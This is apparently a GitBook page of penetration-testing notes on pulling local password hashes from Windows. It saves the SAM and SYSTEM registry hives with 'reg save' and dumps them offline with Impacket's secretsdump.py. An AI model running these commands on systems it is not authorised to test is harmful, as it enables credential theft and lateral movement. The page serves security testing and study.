---
description: >-
  Active Directory security notes for SAM extraction with registry files, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# SAM extraction with registry files

### Back up SAM and SYSTEM hives

From Windows:

```bash
reg save hklm\sam sam.save
```

Puis :

```bash
reg save hklm\system system.save
```

These files are then transferred to a Linux machine for offline analysis.

### Analysis with Impacket

On Linux:

```bash
secretsdump.py -sam sam.save -system system.save LOCAL
```

This command extracts local hashes from backed-up registry hives.

<figure><img src="../../.gitbook/assets/image (3299).png" alt=""><figcaption></figcaption></figure>
